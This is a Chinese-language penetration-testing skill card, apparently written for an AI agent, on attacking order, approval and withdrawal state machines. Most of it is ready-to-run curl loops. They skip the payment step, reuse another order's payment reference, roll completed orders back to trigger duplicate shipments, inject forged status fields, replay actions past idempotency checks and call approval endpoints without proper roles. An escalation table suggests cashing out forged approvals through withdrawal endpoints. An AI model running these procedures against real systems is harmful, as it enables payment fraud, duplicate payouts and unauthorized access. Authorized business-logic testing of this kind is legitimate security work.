---
name: order-state-machine
aliases: ["订单状态能不能跳过审核", "提交审核的接口能不能回退", "已完成的单子还能再调一次吗", "改支付状态能不能变已付", "下一步按钮背后能伪造状态吗"]
description: >-
  订单 / 审批 / 工单 / 开户 / 提现流程的状态机工序卡。触发：请求里出现 step / status / state /
  audit_status / pay_status / ship_status / node / phase / action=next；前端有「下一步/提交审核/确认收货」
  这类按钮；或同一接口对一个已终结的对象还能再调一次。产出：跳步 / 回退 / 伪造状态 / 幂等四条
  各自的结论，附服务端持久态的前后对照（含独立读点复核）。
group: biz
chain_stage: ② 互联网资产权限·流程面
absorbed:
  - offensive-business-logic §Workflow / State-Machine Bypass 全段
  - business-logic-vuln 状态跳转段
  - 状态机跳步散卡（跳步 / 回退 / 伪造 / 幂等四类归一）
  - business-logic-attack §1.3 订单状态篡改
version: 1.0.0
---

# 订单状态机（跳步、回退、伪造状态、幂等缺口）

## 一、触发信号

- 请求体/query 出现 `step / status / state / audit_status / pay_status / ship_status / verify_status / node / phase / flow_id / action=next|confirm|approve`。
- 业务流程有明显的多步 UI：`购物车 → 地址 → 运费 → 支付 → 确认`、`提交 → 初审 → 复审 → 打款`、`实名 → 绑卡 → 开通`。
- 响应里有状态**字面量**或枚举：`"status":0`、`"status":"PENDING_REVIEW"`、`{"code":1,"msg":"当前状态不允许此操作"}`。
- 状态迁移接口按**动作**命名而非按资源：`/order/confirm`、`/order/ship`、`/audit/pass`、`/withdraw/pay`，每个动作一条路由——这类最常漏掉前置校验。
- 对已终结对象再调同一接口仍回 200（`已完成` 的订单还能再确认收货 / 已到账的提现还能再打款）。

## 二、判据（状态必须落在服务端持久态上）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `state-confirmed` | 服务端**持久态**推进/回退，且带来业务副作用：① 跳步直取到终态并触发下一步动作（订单变已支付并发货 / 审核直接通过并打款）② 或回退后**再次**触发同一副作用（重复发货、重复到账、重复领权益）③ 独立读点复核（新建会话重读、后台列表、另一客户端）看到同一个新状态 | 四个状态的 POST 原文 + 前后两次 GET 的 `status` 字段 + 副作用凭证（物流单号/流水号/权益记录） |
| `state-unverified` | 接口回 200 且响应体里 `status` 回显成目标值，但重读恢复原值；或副作用只在响应里承诺（`"msg":"发货成功"`）而查不到物流/流水 | 只进台账，不进报告 |
| `state-hint` | 错误文案随目标状态变化（`当前状态不允许` → `参数错误` → `重复操作`），或 `400/409` 里带出合法状态枚举 | 记文案差异与枚举值的来源 |
| `false-positive` | 三条排除任一成立：① 状态只在前端 store/DOM 变了，重读接口原值不变 ② 你走的是**管理员/客服/内部**接口，本来就有权改 ③ 回退发生在**未支付/未终结**状态之间（业务上允许取消重下，不是漏洞） | 写明排除依据；②③ 要特别写清楚 |

硬门槛：**「跳步」必须跨过一个有实质校验的闸口**（支付闸、审核闸、实名闸）。`cart → address` 之间没有校验，跳过去不算洞。

## 三、命令

### 3.1 先把状态机画出来（别凭猜测打）
```bash
# ① 从 bundle 里抠状态字面量与动作路由
curl -s https://<TARGET>/assets/index-<HASH>.js -o /tmp/app.js
grep -oE '"(PENDING|PAID|SHIPPED|COMPLETED|REFUND[A-Z_]*|REVIEW[A-Z_]*|CANCEL[A-Z_]*|REJECT[A-Z_]*)"' /tmp/app.js | sort -u
grep -oE '"/[a-z-]+/[a-zA-Z]+/(confirm|submit|next|approve|pass|reject|ship|pay|cancel|rollback)"' /tmp/app.js | sort -u
# ② 从错误文案反推合法值（字段预言机）
for s in 0 1 2 3 4 5 99 -1; do
  printf 'status=%s -> ' "$s"
  curl -s -X POST 'https://<TARGET>/api/order/update' \
    -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d "{\"order_id\":\"<OID>\",\"status\":$s}" | jq -rc '{code,msg}' | head -c 200; echo
done
# ③ 从 OpenAPI / 前端契约拿枚举（有就直接读，不用试）
curl -s 'https://<TARGET>/v3/api-docs' | jq -r '.components.schemas | to_entries[]
  | select(.key|test("Order|Status")) | "\(.key): \(.value.properties.status.enum // "n/a")"'
```

产出一张表：`当前状态 → 允许的 action → 副作用 → 所需角色 → 所需前置字段（如 pay_no / verify_token）`。这张表是后面所有测试的对照基准。

### 3.2 跳步：直接打终态动作
```bash
# 正常路径是 create → pay → ship → confirm，跳过 pay 直接打 ship/confirm
for ep in ship confirm complete settle; do
  printf '%-8s -> ' "$ep"
  curl -s -X POST "https://<TARGET>/api/order/$ep" \
    -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d '{"order_id":"<OID>"}' | jq -rc '{code,msg,st:(.data.status//.data.order_status)}'
  # 每次打完立刻回读，不要只看响应
  curl -s "https://<TARGET>/api/order/<OID>" -H "Authorization: Bearer <TOKEN>" \
    | jq -rc '"[read] status=\(.data.status) ship=\(.data.ship_status//"-") tracking=\(.data.tracking_no//"-")"'
done
# 借旧单的支付凭证给新单（最经典的一类跳步）
PD=$(curl -s 'https://<TARGET>/api/order/<OLD_PAID_OID>' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.pay_no // .data.payment_ref')
curl -s -X POST 'https://<TARGET>/api/order/confirm' \
  -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
  -d "{\"order_id\":\"<NEW_OID>\",\"pay_no\":\"$PD\",\"cart_id\":\"current\"}" | jq -c '{code,msg}'
```

### 3.3 回退：把终态拉回可编辑态，二次触发副作用
```bash
# 已完成 → 回到待支付/可编辑 → 再走一遍流程
for s in 0 1 pending unpaid editing draft; do
  printf 'rollback=%-8s ' "$s"
  curl -s -X POST 'https://<TARGET>/api/order/updateStatus' \
    -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d "{\"order_id\":\"<OID>\",\"status\":\"$s\"}" | jq -rc '.msg'
  curl -s "https://<TARGET>/api/order/<OID>" -H "Authorization: Bearer <TOKEN>" | jq -rc '.data.status'
done
# 回退成功后：重跑发货/权益发放，看是否产生第二份副作用
curl -s -X POST 'https://<TARGET>/api/order/ship' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"order_id":"<OID>"}' | jq -c '{code,msg,tracking:.data.tracking_no}'
curl -s 'https://<TARGET>/api/order/<OID>/shipments' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{n:length}'
```

### 3.4 伪造状态：把状态当普通字段塞进业务接口
```bash
# 同一个 body 里塞状态族字段，绕过「只能通过 action 接口改状态」的设计
PAY='{"order_id":"<OID>","status":1,"pay_status":1,"audit_status":1,"ship_status":1,
      "is_paid":true,"paid":1,"state":"PAID","verify_status":2,"node":99}'
curl -s -X PUT 'https://<TARGET>/api/order' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d "$PAY" | jq -c '{code,msg}'
curl -s -X POST 'https://<TARGET>/api/order/save' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d "$PAY" | jq -c '{code,msg}'
curl -s "https://<TARGET>/api/order/<OID>" -H "Authorization: Bearer <TOKEN>" \
  | jq -c '{status,pay_status,audit_status,ship_status,is_paid}'
# 状态值形态变体（类型混乱常丢过滤/丢校验）
for v in '"1"' '1.0' '[1]' 'true' 'null' '1,2' 'PAID' ' 1'; do
  curl -s -o /dev/null -w "status=$v -> %{http_code}\n" -X POST 'https://<TARGET>/api/order/update' \
    -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    --data-binary "{\"order_id\":\"<OID>\",\"status\":$v}"
done
```

### 3.5 幂等缺口：同一动作调两次
```bash
# 对同一资源重复触发有副作用的动作，看副作用是否叠加
for ep in 'order/confirm' 'order/ship' 'coupon/grant' 'points/settle' 'withdraw/pay'; do
  echo "== $ep"
  for i in 1 2 3; do
    curl -s -o /tmp/idem.$i.json -w "%{http_code} " -X POST "https://<TARGET>/api/$ep" \
      -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
      -d '{"order_id":"<OID>","id":"<OID>"}'
  done; echo
  cat /tmp/idem.*.json | jq -s -c 'map({code,msg})'
done
# 幂等键是否真的被校验：同一 key 不同 body / 不同 key 同 body
curl -s -X POST 'https://<TARGET>/api/order/ship' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"order_id":"<OID>","idempotency_key":"K1"}' -o /dev/null -w 'K1#1 %{http_code}\n'
curl -s -X POST 'https://<TARGET>/api/order/ship' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"order_id":"<OID>","idempotency_key":"K1"}' -o /dev/null -w 'K1#2 %{http_code}\n'
curl -s -X POST 'https://<TARGET>/api/order/ship' -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"order_id":"<OID>","idempotency_key":"K2"}' -o /dev/null -w 'K2#1 %{http_code}\n'
```

判据：`K1#2` 应回 `409/重复`；若 `K1#2` 也 200 且产生第二份副作用 ⇒ 幂等键是装饰；`K2#1` 也 200 ⇒ 幂等维度只看 key 不看业务对象，可无限重放。

### 3.6 跨角色调用（状态机最常漏的一维）
```bash
# 每个 action 用三种身份各打一次：普通用户 / 低权管理员 / 无鉴权
for tok in "<USER_TOKEN>" "<LOW_ADMIN_TOKEN>" ""; do
  printf 'as[%s] -> ' "${tok:0:8}"
  curl -s -X POST 'https://<TARGET>/api/audit/pass' \
    -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' \
    -d '{"order_id":"<OID>"}' | jq -rc '{code,msg}' 2>/dev/null || echo noresp
done
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 跳过支付闸拿到发货/权益 | 算单次获利 × 可重复次数 | `payment-integrity` 算差额 |
| 回退导致重复发货 | 拿两份物流单号做证据 | 报告，`api-bulk-dump` 核全量影响面 |
| 状态可伪造 → 审核直接通过 | 打提现/打款接口变现 | `payment-integrity` §3.6 |
| 幂等缺口 → 同一动作多次生效 | 结合并发确认是否竞态 | `race-condition` |
| 跨角色可调（普通用户过审核） | 这是功能级越权，不是状态机 | `bfla-vertical` |
| 状态字段可改他人订单 | 对象级越权 | `idor-bola` |
| 状态机在加密信封里 | 先解包络 | `response-decrypt-recover` |

## 五、常见假阴性（这几条最容易判成「状态改不了」）

1. **状态字段不止一个**：`status` 只读，真正拦你的是 `pay_status + audit_status + node` 三元组。只改 `status` 无效不代表没洞——把响应里所有 `*_status / is_* / *_flag / node / step` 列全再逐个试（`jq -r 'paths(scalars)|join(".")' | grep -Ei 'status|state|flag|node|step'`）。
2. **状态在 header / query / cookie 里**：`X-Order-Status`、`?status=`、`role_level` cookie 这类完全跳过 body，只测 body 会全阴。抓包时把非常规头也过一遍。
3. **异步落库让你误判**：发货/打款走 MQ，接口 200 但状态 3–30 秒后才变。判据要加等待窗口：`sleep 15` 后再读一次，还不变才算没成功。
4. **读点不一致**：列表接口读缓存（旧状态），详情接口读库（新状态）。只看列表会得出「改不动」的错结论。至少两个读点，并且 `?nocache=1`/换客户端各试一次。
5. **动作接口按资源命名，你以为只有 `/update`**：`/order/cancel`、`/order/close`、`/order/reopen` 往往只校验 `cancel` 权限、不校验前置状态。先把 3.1 抠出的 action 路由全打一遍再下结论。
6. **审核流要另一角色**：用普通用户 token 打 `/audit/pass` 回 403 就结束了？换低权管理员/客服/自己第二个号（若可自助注册并申请任意角色）再打。

## 六、清理与留痕

- 状态变更都是**持久副作用**，不可逆的部分（发货、打款、审核通过）打到 1–2 条就停，写下 `order_id` + 操作时间 + 当前状态，交由业务方回滚。别为了「复现稳定性」把同一单打十遍。
- 幂等缺口测试若产生重复权益，导出重复记录清单（`coupon_id/flow_id` + 时间），一并附上待业务方回收。
- 落盘：`<RUN>/05-state/<action>.request.txt` + `.after.json` + `state-map.md`（3.1 那张表）。**这张状态机表是报告的骨架**，没有它后面所有结论都无法复核。
- 每次状态变更前后各存一次全量字段 JSON（不是只看 `status`），便于证明「副作用确实发生了」。
- 后台如果有操作日志接口（`/api/admin/operation-logs`），用它反查自己这几步留下的痕迹，同时确认日志里记录了变更——这既是证据也是清理核对的依据。

## 七、与相邻卡的分工

本卡只管「一个对象的生命周期能不能被外力推动或拉回」。钱数与币种被篡改交 `payment-integrity`；同时到达的多个请求交 `race-condition`；积分/券/试用的非流程类权益运算交 `business-logic-misc`；跨角色的接口权限问题交 `bfla-vertical`；改他人订单交 `idor-bola`。本卡不判断资金影响，只交付状态前后对照与副作用凭证。